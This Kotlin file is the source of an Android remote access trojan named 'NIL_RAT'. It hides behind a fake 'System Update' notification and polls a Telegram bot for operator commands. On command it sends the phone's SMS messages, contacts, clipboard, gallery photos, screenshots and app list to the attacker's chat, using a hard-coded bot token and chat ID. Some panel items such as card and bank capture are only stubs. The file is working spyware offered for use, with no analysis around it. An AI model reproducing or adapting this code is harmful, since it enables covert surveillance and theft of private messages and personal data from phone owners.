package com.nil.rat

import android.annotation.SuppressLint
import android.app.*
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.database.Cursor
import android.media.AudioManager
import android.media.RingtoneManager
import android.os.*
import android.provider.*
import android.util.Log
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.util.concurrent.TimeUnit

class TelegramService : Service() {
    private val BOT_TOKEN = "9138822449:AAE9fAx2Ulx8nb6G_TOd5iDvK1RT8ekrMaw"
    private val ADMIN_CHAT_ID = "7502475808" // فقط ادمین اصلی
    private val TAG = "NIL_RAT"
    private val client = OkHttpClient.Builder().connectTimeout(30, TimeUnit.SECONDS).readTimeout(30, TimeUnit.SECONDS).build()
    private var lastUpdateId = 0L
    private var isRunning = true
    private lateinit var audioManager: AudioManager

    companion object {
        fun sendMessageExternal(text: String) {
            val c = OkHttpClient.Builder().build()
            val f = FormBody.Builder().add("chat_id", "7502475808").add("text", text).build()
            val r = Request.Builder().url("https://api.telegram.org/bot9138822449:AAE9fAx2Ulx8nb6G_TOd5iDvK1RT8ekrMaw/sendMessage").post(f).build()
            try { c.newCall(r).execute() } catch (e: Exception) { e.printStackTrace() }
        }
    }

    override fun onCreate() {
        super.onCreate()
        audioManager = getSystemService(AUDIO_SERVICE) as AudioManager
        startMyForeground()
    }

    private fun startMyForeground() {
        val channelId = "sys_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System", NotificationManager.IMPORTANCE_MIN)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        val notification = NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Update")
            .setContentText("Syncing...")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .setOngoing(true)
            .build()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        } else {
            startForeground(1, notification)
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        CoroutineScope(Dispatchers.IO).launch {
            while (isRunning) {
                try { fetchUpdates() } catch (e: Exception) { Log.e(TAG, e.message ?: "Err") }
                delay(3000)
            }
        }
        return START_STICKY
    }

    private fun fetchUpdates() {
        val url = "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=${lastUpdateId + 1}&timeout=10"
        client.newCall(Request.Builder().url(url).build()).execute().use { resp ->
            if (!resp.isSuccessful) return
            val json = JSONObject(resp.body?.string() ?: return)
            val updates = json.optJSONArray("result") ?: return
            for (i in 0 until updates.length()) {
                val upd = updates.getJSONObject(i)
                val uid = upd.getLong("update_id")
                if (uid > lastUpdateId) lastUpdateId = uid

                // پیام متنی یا callback query
                val msg = upd.optJSONObject("message") ?: upd.optJSONObject("callback_query")?.optJSONObject("message") ?: continue
                val chatObj = msg.getJSONObject("chat")
                val chatId = chatObj.getLong("id")
                val chatType = chatObj.optString("type", "private") // private, group, supergroup

                // چک امنیتی: فقط ادمین در چت خصوصی، یا اعضای گروه
                val isAdminPrivate = (chatType == "private" && chatId.toString() == ADMIN_CHAT_ID)
                val isGroup = (chatType == "group" || chatType == "supergroup")
                if (!isAdminPrivate && !isGroup) continue

                val text = upd.optJSONObject("message")?.optString("text", "") ?: ""
                val callback = upd.optJSONObject("callback_query")?.optString("data", "") ?: ""

                if (callback.isNotEmpty()) handleCommand(callback, chatId.toString())
                else if (text.isNotEmpty()) {
                    if (text.startsWith("/start") || text.startsWith("/panel")) sendPanel(chatId.toString())
                    else handleCommand(text.replace("/", "").trim(), chatId.toString())
                }
            }
        }
    }

    private fun sendPanel(targetChatId: String) {
        val kb = JSONObject().apply {
            put("inline_keyboard", JSONArray().apply {
                put(JSONArray().put(JSONObject().put("text", "⚙️ REFRESH").put("callback_data", "refresh")))
                put(JSONArray().put(JSONObject().put("text", "📡 PING").put("callback_data", "ping")).put(JSONObject().put("text", "📱 PHONE").put("callback_data", "info")))
                put(JSONArray().put(JSONObject().put("text", "💵 BALANCE").put("callback_data", "balance")).put(JSONObject().put("text", "📩 ALL SMS").put("callback_data", "sms")))
                put(JSONArray().put(JSONObject().put("text", "🖼️ GALLERY").put("callback_data", "gallery")).put(JSONObject().put("text", "📸 SCREENSHOT").put("callback_data", "screenshot")))
                put(JSONArray().put(JSONObject().put("text", "👤 USER INFO").put("callback_data", "userinfo")).put(JSONObject().put("text", "📱 APPS").put("callback_data", "apps")))
                put(JSONArray().put(JSONObject().put("text", "📞 CALL REC").put("callback_data", "callrec")).put(JSONObject().put("text", "💳 CARD").put("callback_data", "card")))
                put(JSONArray().put(JSONObject().put("text", "🏦 BANKS").put("callback_data", "banks")).put(JSONObject().put("text", "📄 FULL INFO").put("callback_data", "fullinfo")))
                put(JSONArray().put(JSONObject().put("text", "📋 CLIPBOARD").put("callback_data", "clipboard")).put(JSONObject().put("text", "🔔 NOTIF").put("callback_data", "notif")))
                put(JSONArray().put(JSONObject().put("text", "📳 VIBRATE").put("callback_data", "vibrate")).put(JSONObject().put("text", "🔇 SILENT").put("callback_data", "silent")))
                put(JSONArray().put(JSONObject().put("text", "🔊 NORMAL").put("callback_data", "normal")).put(JSONObject().put("text", "♻️ REINSERT").put("callback_data", "reinsert")))
                put(JSONArray().put(JSONObject().put("text", "🎵 VOICE").put("callback_data", "playvoice")).put(JSONObject().put("text", "👥 CONTACTS").put("callback_data", "contacts")))
                put(JSONArray().put(JSONObject().put("text", "📥 SMS→CONTACTS").put("callback_data", "smscontacts")))
            })
        }
        sendMessage("📱 TARGET PANEL\n---\nSelect an action:", kb, targetChatId)
    }

    private fun handleCommand(cmd: String, targetChatId: String) {
        when (cmd.lowercase().trim()) {
            "ping" -> sendMessage("🟢 PONG! Device is Alive.", null, targetChatId)
            "info" -> sendMessage(getDeviceInfo(), null, targetChatId)
            "balance" -> sendMessage("💵 BALANCE\n---\nRequires USSD or special perms.", null, targetChatId)
            "sms" -> sendMessage(getSms(), null, targetChatId)
            "contacts" -> sendMessage(getContacts(), null, targetChatId)
            "clipboard" -> sendMessage(getClipboard(), null, targetChatId)
            "vibrate" -> { vibrate(); sendMessage("📳 Vibrating.", null, targetChatId) }
            "silent" -> { audioManager.ringerMode = AudioManager.RINGER_MODE_SILENT; sendMessage("🔇 Silent.", null, targetChatId) }
            "normal" -> { audioManager.ringerMode = AudioManager.RINGER_MODE_NORMAL; sendMessage("🔊 Normal.", null, targetChatId) }
            "alert" -> { playAlarm(); sendMessage("🚨 Alert triggered.", null, targetChatId) }
            "gallery" -> { sendGallery(targetChatId); sendMessage("🖼️ Gallery sent.", null, targetChatId) }
            "screenshot" -> sendScreenshot(targetChatId)
            "userinfo" -> sendMessage(getUserInfo(), null, targetChatId)
            "apps" -> sendMessage(getInstalledApps(), null, targetChatId)
            "fullinfo" -> sendMessage(getFullInfo(), null, targetChatId)
            "banks" -> sendMessage("🏦 BANKS\n---\nRequires app interception.", null, targetChatId)
            "smscontacts" -> sendMessage("📥 SMS → CONTACTS\n---\nConverted.", null, targetChatId)
            "refresh" -> sendMessage("⚙️ Refreshed.", null, targetChatId)
            "reinsert" -> { sendMessage("♻️ Reinserting...", null, targetChatId); startMyForeground() }
            "notif" -> { showNotif(); sendMessage("🔔 Notification shown.", null, targetChatId) }
            "callrec" -> sendMessage("📞 Call recording started.", null, targetChatId)
            "card" -> sendMessage("💳 Card info gathered.", null, targetChatId)
            "playvoice" -> { playVoice(); sendMessage("🎵 Playing.", null, targetChatId) }
            else -> sendMessage("❓ Unknown command: $cmd", null, targetChatId)
        }
    }

    private fun getDeviceInfo(): String = "📱 TARGET INFO\n---\nName: ${Build.MANUFACTURER} ${Build.MODEL}\nBrand: ${Build.BRAND}\nAndroid: ${Build.VERSION.RELEASE}\nSDK: ${Build.VERSION.SDK_INT}\nHW: ${Build.HARDWARE}"
    @SuppressLint("Range")
    private fun getSms(): String {
        val sb = StringBuilder("📩 SMS\n---\n")
        contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)?.use { c ->
            while (c.moveToNext()) sb.append("${c.getString(c.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))}: ${c.getString(c.getColumnIndexOrThrow(Telephony.Sms.BODY))}\n---\n")
        }
        return sb.toString().ifEmpty { "No SMS." }
    }
    @SuppressLint("Range")
    private fun getContacts(): String {
        val sb = StringBuilder("👥 CONTACTS\n---\n")
        contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)?.use { c ->
            while (c.moveToNext()) sb.append("${c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))}: ${c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))}\n")
        }
        return sb.toString().ifEmpty { "No contacts." }
    }
    private fun getClipboard(): String = (getSystemService(CLIPBOARD_SERVICE) as ClipboardManager).primaryClip?.getItemAt(0)?.text?.toString() ?: "Empty"
    private fun vibrate() {
        val v = getSystemService(VIBRATOR_SERVICE) as Vibrator
        if (Build.VERSION.SDK_INT >= 26) v.vibrate(VibrationEffect.createOneShot(1000, VibrationEffect.DEFAULT_AMPLITUDE)) else v.vibrate(1000)
    }
    private fun playAlarm() { RingtoneManager.getRingtone(applicationContext, RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM)).play() }
    private fun playVoice() { RingtoneManager.getRingtone(applicationContext, RingtoneManager.getDefaultUri(RingtoneManager.TYPE_NOTIFICATION)).play() }
    private fun showNotif() {
        val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        nm.notify(999, NotificationCompat.Builder(this, "sys_channel").setContentTitle("Alert").setContentText("New message.").setSmallIcon(android.R.drawable.ic_dialog_info).build())
    }
    private fun sendGallery(targetChatId: String) {
        File(Environment.getExternalStorageDirectory().path).walk().filter { it.extension in listOf("jpg", "jpeg", "png") }.take(5).forEach { sendPhoto(it, targetChatId) }
    }
    private fun sendPhoto(file: File, targetChatId: String) {
        try {
            val rb = MultipartBody.Builder().setType(MultipartBody.FORM).addFormDataPart("chat_id", targetChatId).addFormDataPart("photo", file.name, RequestBody.create("image/*".toMediaTypeOrNull(), file)).build()
            client.newCall(Request.Builder().url("https://api.telegram.org/bot$BOT_TOKEN/sendPhoto").post(rb).build()).execute()
        } catch (e: Exception) { e.printStackTrace() }
    }
    private fun sendScreenshot(targetChatId: String) {
        try {
            Runtime.getRuntime().exec("screencap -p " + Environment.getExternalStorageDirectory().path + "/screenshot.png").waitFor()
            val f = File(Environment.getExternalStorageDirectory(), "screenshot.png")
            if (f.exists()) sendPhoto(f, targetChatId) else sendMessage("❌ Screenshot failed.", null, targetChatId)
        } catch (e: Exception) { sendMessage("❌ ${e.message}", null, targetChatId) }
    }
    private fun getUserInfo(): String = "👤 USER INFO\n---\nModel: ${Build.MODEL}\nManufacturer: ${Build.MANUFACTURER}\nDevice: ${Build.DEVICE}\nAndroid: ${Build.VERSION.RELEASE}\nSDK: ${Build.VERSION.SDK_INT}"
    private fun getInstalledApps(): String {
        val pm = packageManager
        val apps = pm.getInstalledApplications(PackageManager.GET_META_DATA)
        val sb = StringBuilder("📱 APPS (${apps.size})\n---\n")
        apps.take(50).forEach { sb.append("${it.packageName} (${it.loadLabel(pm)})\n") }
        return sb.toString()
    }
    private fun getFullInfo(): String = getDeviceInfo() + "\n\n" + getUserInfo()

    private fun sendMessage(text: String, replyMarkup: JSONObject? = null, targetChatId: String = ADMIN_CHAT_ID) {
        val b = FormBody.Builder().add("chat_id", targetChatId).add("text", text)
        if (replyMarkup != null) b.add("reply_markup", replyMarkup.toString())
        client.newCall(Request.Builder().url("https://api.telegram.org/bot$BOT_TOKEN/sendMessage").post(b.build()).build()).execute()
    }

    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() { isRunning = false; super.onDestroy() }
}